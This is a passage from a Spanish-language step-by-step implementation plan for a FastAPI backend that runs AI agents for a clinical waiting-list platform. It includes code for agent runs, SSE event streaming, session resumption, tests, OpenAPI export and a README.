            fallo = Evento(tipo="fin", contenido=f'{{"estado": "fallida", "error": "{exc}"}}')
            sesion.add(
                EventoCorrida(
                    corrida_id=corrida_id, orden=orden, tipo=fallo.tipo,
                    contenido=fallo.contenido,
                )
            )
            await bus.publicar(corrida_id, fallo)
        finally:
            corrida.terminada_en = datetime.now(timezone.utc)
            await sesion.commit()
            await bus.cerrar(corrida_id)


async def eventos_persistidos(sesion, corrida_id: uuid.UUID) -> list[EventoCorrida]:
    resultado = await sesion.scalars(
        sa.select(EventoCorrida)
        .where(EventoCorrida.corrida_id == corrida_id)
        .order_by(EventoCorrida.orden)
    )
    return list(resultado)
```

- [ ] **Step 6: Implementar `app/api/corridas.py`**

```python
"""Lanzar corridas de agente y seguirlas en vivo."""

import asyncio
import uuid
from collections.abc import AsyncIterator

from fastapi import APIRouter, BackgroundTasks, Depends, HTTPException
from pydantic import BaseModel
from sqlalchemy.ext.asyncio import AsyncSession
from sse_starlette.sse import EventSourceResponse

from app.corridas.bus import bus
from app.corridas.servicio import AGENTES, ejecutar_corrida, eventos_persistidos
from app.db.modelos import Corrida
from app.db.sesion import obtener_sesion, session_factory_de_la_app

router = APIRouter(tags=["corridas"])


class CorridaSalida(BaseModel):
    id: uuid.UUID
    agente: str
    estado: str
    session_id: str | None
    costo_usd: float | None
    error: str | None

    model_config = {"from_attributes": True}


@router.post("/agentes/{agente}/corridas", response_model=CorridaSalida, status_code=201)
async def lanzar_corrida(
    agente: str,
    tareas: BackgroundTasks,
    sesion: AsyncSession = Depends(obtener_sesion),
):
    if agente not in AGENTES:
        raise HTTPException(
            status_code=404,
            detail={
                "error": "agente_desconocido",
                "detalle": f"agentes disponibles: {', '.join(AGENTES)}",
            },
        )

    corrida = Corrida(agente=agente, estado="en_curso")
    sesion.add(corrida)
    await sesion.flush()
    await sesion.commit()

    tareas.add_task(
        ejecutar_corrida, corrida.id, agente, session_factory_de_la_app()
    )
    return CorridaSalida.model_validate(corrida)


@router.get("/corridas", response_model=list[CorridaSalida])
async def listar_corridas(sesion: AsyncSession = Depends(obtener_sesion)):
    import sqlalchemy as sa

    resultado = await sesion.scalars(
        sa.select(Corrida).order_by(Corrida.iniciada_en.desc())
    )
    return list(resultado)


@router.get("/corridas/{corrida_id}", response_model=CorridaSalida)
async def obtener_corrida(
    corrida_id: uuid.UUID, sesion: AsyncSession = Depends(obtener_sesion)
):
    corrida = await sesion.get(Corrida, corrida_id)
    if corrida is None:
        raise HTTPException(
            status_code=404,
            detail={"error": "corrida_no_encontrada", "detalle": str(corrida_id)},
        )
    return CorridaSalida.model_validate(corrida)


@router.get("/corridas/{corrida_id}/eventos")
async def eventos(
    corrida_id: uuid.UUID, sesion: AsyncSession = Depends(obtener_sesion)
):
    """Stream SSE de la corrida.

    Primero reproduce los eventos ya persistidos y despues sigue en vivo, para
    que un cliente que se conecta tarde o se reconecta no pierda nada.
    """
    corrida = await sesion.get(Corrida, corrida_id)
    if corrida is None:
        raise HTTPException(
            status_code=404,
            detail={"error": "corrida_no_encontrada", "detalle": str(corrida_id)},
        )

    cola = bus.suscribir(corrida_id)
    historicos = await eventos_persistidos(sesion, corrida_id)
    ya_terminada = corrida.estado in {"terminada", "fallida"}

    async def generar() -> AsyncIterator[dict]:
        vistos = set()
        try:
            for evento in historicos:
                vistos.add(evento.orden)
                yield {"event": evento.tipo, "data": evento.contenido}

            if ya_terminada:
                yield {"event": "fin", "data": f'{{"estado": "{corrida.estado}"}}'}
                return

            while True:
                evento = await cola.get()
                if evento is None:
                    break
                yield {"event": evento.tipo, "data": evento.contenido}
        except asyncio.CancelledError:
            raise
        finally:
            bus.desuscribir(corrida_id, cola)

    return EventSourceResponse(generar())
```

- [ ] **Step 7: Montar el router**

En `app/main.py`, importar `corridas` y añadir `app.include_router(corridas.router)`.

- [ ] **Step 8: Ejecutar los tests para verificar que pasan**

Run: `uv run pytest tests/test_corridas.py -v`
Expected: PASS, 7 tests.

- [ ] **Step 9: Commit**

```bash
git add app/corridas app/api/corridas.py app/main.py tests/test_corridas.py
git commit -m "feat: corridas de agente con traza persistida y streaming SSE"
```

---

### Task 10: Reanudar una corrida

**Files:**
- Modify: `app/api/corridas.py`, `tests/test_corridas.py`

**Interfaces:**
- Consumes: `ejecutar_corrida(..., resume=...)`, campo `Corrida.session_id`.
- Produces: `POST /corridas/{id}/continuar` con cuerpo `{"instruccion": str}`, que crea una **corrida nueva** ligada a la sesión anterior.

- [ ] **Step 1: Escribir los tests que fallan**

Añadir a `tests/test_corridas.py`:

```python
async def test_continuar_una_corrida_en_curso_devuelve_409(cliente, sesion):
    corrida = Corrida(agente="recolector", estado="en_curso")
    sesion.add(corrida)
    await sesion.flush()

    respuesta = await cliente.post(
        f"/corridas/{corrida.id}/continuar", json={"instruccion": "Profundiza."}
    )

    assert respuesta.status_code == 409
    assert respuesta.json()["error"] == "corrida_en_curso"


async def test_continuar_sin_session_id_devuelve_409(cliente, sesion):
    corrida = Corrida(agente="recolector", estado="terminada", session_id=None)
    sesion.add(corrida)
    await sesion.flush()

    respuesta = await cliente.post(
        f"/corridas/{corrida.id}/continuar", json={"instruccion": "Profundiza."}
    )

    assert respuesta.status_code == 409
    assert respuesta.json()["error"] == "sin_sesion_reanudable"


async def test_continuar_crea_una_corrida_nueva_con_la_misma_sesion(
    cliente, sesion, monkeypatch
):
    llamadas = {}

    async def espia(corrida_id, agente, factory, prompt=None, resume=None):
        llamadas["resume"] = resume
        llamadas["prompt"] = prompt

    monkeypatch.setattr("app.api.corridas.ejecutar_corrida", espia)

    anterior = Corrida(agente="contralor", estado="terminada", session_id="ses-123")
    sesion.add(anterior)
    await sesion.flush()

    respuesta = await cliente.post(
        f"/corridas/{anterior.id}/continuar",
        json={"instruccion": "Revisa tambien los ambar."},
    )

    assert respuesta.status_code == 201
    cuerpo = respuesta.json()
    assert cuerpo["id"] != str(anterior.id)
    assert cuerpo["agente"] == "contralor"
```

- [ ] **Step 2: Ejecutar los tests para verificar que fallan**

Run: `uv run pytest tests/test_corridas.py -k continuar -v`
Expected: FAIL con 405 — la ruta no existe.

- [ ] **Step 3: Implementar el endpoint**

Añadir a `app/api/corridas.py`:

```python
class InstruccionContinuacion(BaseModel):
    instruccion: str


@router.post(
    "/corridas/{corrida_id}/continuar", response_model=CorridaSalida, status_code=201
)
async def continuar_corrida(
    corrida_id: uuid.UUID,
    cuerpo: InstruccionContinuacion,
    tareas: BackgroundTasks,
    sesion: AsyncSession = Depends(obtener_sesion),
):
    """Reanuda la sesion del SDK de una corrida ya terminada.

    El `session_id` se conoce recien al final de la corrida original, asi que
    reanudar una corrida en curso no es posible.
    """
    anterior = await sesion.get(Corrida, corrida_id)
    if anterior is None:
        raise HTTPException(
            status_code=404,
            detail={"error": "corrida_no_encontrada", "detalle": str(corrida_id)},
        )
    if anterior.estado == "en_curso":
        raise HTTPException(
            status_code=409,
            detail={
                "error": "corrida_en_curso",
                "detalle": "El identificador de sesion solo existe al terminar la corrida.",
            },
        )
    if anterior.session_id is None:
        raise HTTPException(
            status_code=409,
            detail={
                "error": "sin_sesion_reanudable",
                "detalle": "La corrida no dejo un identificador de sesion.",
            },
        )

    nueva = Corrida(agente=anterior.agente, estado="en_curso")
    sesion.add(nueva)
    await sesion.flush()
    await sesion.commit()

    tareas.add_task(
        ejecutar_corrida,
        nueva.id,
        anterior.agente,
        session_factory_de_la_app(),
        cuerpo.instruccion,
        anterior.session_id,
    )
    return CorridaSalida.model_validate(nueva)
```

- [ ] **Step 4: Ejecutar los tests para verificar que pasan**

Run: `uv run pytest tests/test_corridas.py -v`
Expected: PASS, 10 tests.

- [ ] **Step 5: Commit**

```bash
git add app/api/corridas.py tests/test_corridas.py
git commit -m "feat: reanudar la sesion de una corrida terminada"
```

---

### Task 11: Contrato OpenAPI, prueba con modelo real y README

**Files:**
- Create: `scripts/exportar_openapi.py`, `docs/openapi.json`, `tests/test_recolector_real.py`, `README.md`
- Modify: `pyproject.toml`

**Interfaces:**
- Consumes: `crear_app()`.
- Produces: `docs/openapi.json` versionado y el comando `uv run python scripts/exportar_openapi.py`.

- [ ] **Step 1: Escribir el script de exportación**

Crear `scripts/exportar_openapi.py`:

```python
"""Exporta el contrato OpenAPI a docs/openapi.json.

Ese archivo es la fuente de verdad para tipar el cliente de web/. Se versiona,
de modo que cualquier cambio de contrato aparezca en el diff.
"""

import json
from pathlib import Path

from app.main import crear_app

DESTINO = Path(__file__).resolve().parent.parent / "docs" / "openapi.json"


def main() -> None:
    esquema = crear_app().openapi()
    DESTINO.parent.mkdir(parents=True, exist_ok=True)
    DESTINO.write_text(json.dumps(esquema, indent=2, ensure_ascii=False) + "\n")
    print(f"Contrato escrito en {DESTINO}")


if __name__ == "__main__":
    main()
```

- [ ] **Step 2: Ejecutar el script y verificar el contrato**

Run: `uv run python scripts/exportar_openapi.py`
Expected: imprime la ruta y crea `docs/openapi.json`.

Run: `uv run python -c "import json; d=json.load(open('docs/openapi.json')); print(sorted(d['paths']))"`
Expected: la lista incluye `/cola`, `/corridas`, `/corridas/{corrida_id}/continuar`, `/corridas/{corrida_id}/eventos`, `/fuentes`, `/incidencias`, `/incidencias/{incidencia_id}`, `/listas`, `/metricas`, `/pacientes`, `/pacientes/{paciente_id}`, `/propuestas/{propuesta_id}`, `/salud`, `/agentes/{agente}/corridas`.

- [ ] **Step 3: Escribir la prueba con modelo real**

Crear `tests/test_recolector_real.py`:

```python
"""Prueba de extremo a extremo con el modelo real.

Excluida por defecto (`addopts = -m 'not llm'`). Para correrla:
    uv run pytest -m llm -v
Requiere ANTHROPIC_API_KEY y la carpeta datos_muestra.
"""

import uuid

import pytest
import sqlalchemy as sa

from app.corridas.servicio import ejecutar_corrida
from app.db.modelos import Corrida, Episodio, Incidencia


# No usa la fixture `sesion`: esa corre dentro de una transaccion que se revierte,
# y la corrida hace commit desde otra conexion, asi que no veria los datos.
@pytest.mark.llm
async def test_una_corrida_del_recolector_produce_episodios_e_incidencias(
    engine_pruebas,
):
    from sqlalchemy.ext.asyncio import async_sessionmaker

    factory = async_sessionmaker(engine_pruebas, expire_on_commit=False)

    corrida_id = uuid.uuid4()
    async with factory() as preparacion:
        preparacion.add(Corrida(id=corrida_id, agente="recolector", estado="en_curso"))
        await preparacion.commit()

    await ejecutar_corrida(corrida_id, "recolector", factory)

    async with factory() as verificacion:
        episodios = await verificacion.scalar(
            sa.select(sa.func.count()).select_from(Episodio)
        )
        incidencias = await verificacion.scalar(
            sa.select(sa.func.count()).select_from(Incidencia)
        )
        final = await verificacion.get(Corrida, corrida_id)

    assert final.estado == "terminada", final.error
    assert episodios >= 1, "El Recolector no registro ningun episodio."
    assert incidencias >= 1, "La fila defectuosa del CSV debio generar una incidencia."

    # Deja la base limpia: esta prueba escribe fuera de la transaccion de test.
    async with factory() as limpieza:
        for tabla in ("hito", "propuesta", "incidencia", "episodio", "paciente",
                      "evento_corrida", "corrida", "fuente"):
            await limpieza.execute(sa.text(f"DELETE FROM {tabla}"))
        await limpieza.commit()
```

- [ ] **Step 4: Correr la suite completa sin el modelo**

Run: `uv run pytest -v`
Expected: PASS. La prueba `llm` aparece deseleccionada.

- [ ] **Step 5: Correr la prueba con modelo real una vez**

Run: `ANTHROPIC_API_KEY=... uv run pytest -m llm -v`
Expected: PASS. Si falla por el prompt (por ejemplo, el agente no levanta la incidencia), ajustar `PROMPT_RECOLECTOR` en `app/agentes/recolector.py` —no la aserción— y volver a correr.

- [ ] **Step 6: Escribir el README**

Crear `README.md`:

```markdown
# Talacea — backend de agentes

Backend FastAPI que implementa con el Claude Agent SDK los agentes **Recolector**
y **Contralor** de la plataforma de gestion de listas de espera.

Ningun agente actua sin aprobacion humana: el Contralor no expone ninguna
herramienta que mute el estado clinico, solo puede crear propuestas pendientes.

## Puesta en marcha

```bash
uv sync
cp .env.example .env          # completar ANTHROPIC_API_KEY
docker compose up -d
docker compose exec db psql -U talacea -c "CREATE DATABASE talacea_test;"
uv run alembic upgrade head
uv run uvicorn app.main:app --reload --workers 1
```

**Un solo worker.** El SDK guarda los transcripts de sesion en disco, en un
directorio derivado del `cwd`. Con varios procesos, reanudar una corrida falla de
forma intermitente. Los datos clinicos viven en Postgres y no dependen de esto.

## Pruebas

```bash
uv run pytest                 # suite completa sin llamar al modelo
uv run pytest -m llm          # prueba de extremo a extremo con el modelo real
```

## Contrato

```bash
uv run python scripts/exportar_openapi.py
```

`docs/openapi.json` se versiona y es la fuente de verdad para tipar el cliente de
`web/`.

## Documentos

- Diseno: `docs/superpowers/specs/2026-08-05-agentes-backend-design.md`
- Plan: `docs/superpowers/plans/2026-08-05-agentes-backend.md`
```

- [ ] **Step 7: Commit**

```bash
git add scripts docs/openapi.json tests/test_recolector_real.py README.md
git commit -m "feat: contrato OpenAPI versionado, prueba con modelo real y README"
```

---

## Verificación final

- [ ] `uv run pytest -v` — toda la suite en verde sin llamar al modelo.
- [ ] `uv run pytest -m llm -v` — la corrida real del Recolector produce episodios e incidencias.
- [ ] `uv run ruff check app tests scripts` — sin hallazgos.
- [ ] `uv run python scripts/exportar_openapi.py && git diff --exit-code docs/openapi.json` — el contrato versionado está al día.
- [ ] Prueba manual del stream: levantar el servidor, `curl -N -X POST localhost:8000/agentes/recolector/corridas` y luego `curl -N localhost:8000/corridas/<id>/eventos` — deben verse eventos `texto` y `herramienta` y cerrar con `fin`.
